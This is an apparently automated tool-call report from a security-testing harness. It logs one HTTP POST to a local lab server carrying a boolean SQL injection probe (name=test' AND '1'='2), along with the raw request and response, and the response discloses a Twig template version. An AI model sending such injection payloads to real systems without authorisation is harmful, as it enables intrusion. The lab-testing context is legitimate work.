# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: sqli_logic_test_false
- **Call ID**: 3KkyfhwGcMiE5uwkHAwAbrMvpVm

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: name=test' AND '1'='2
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:8080/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/)
[info] request packet (270 bytes):
POST / HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 31
Content-Type: application/x-www-form-urlencoded

name=test%27+AND+%271%27%3D%272
[info] remote 127.0.0.1:8080 is open
[info] dns: 136ns, connect: 170.823µs, server: 12.46379ms, total: 13.42392ms
[info] response: HTTP/1.1 200 OK (body size: 189)
[info] response packet [size:387] saved to /home/djx/yakit-projects/temp/http-response-2126304313.txt
[info] response packet (387 bytes):
HTTP/1.1 200 OK
Date: Thu, 10 Dec 2026 01:59:25 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 189

<strong>test' AND '1'='2 is in stock! Come back and test another one. </strong><br/>Twig version: 1.19.0<br/>Loaded extension: core, escaper, optimizer<br/><br/><a href="index.php">Back</a>
``````````

## STDERR

(empty)
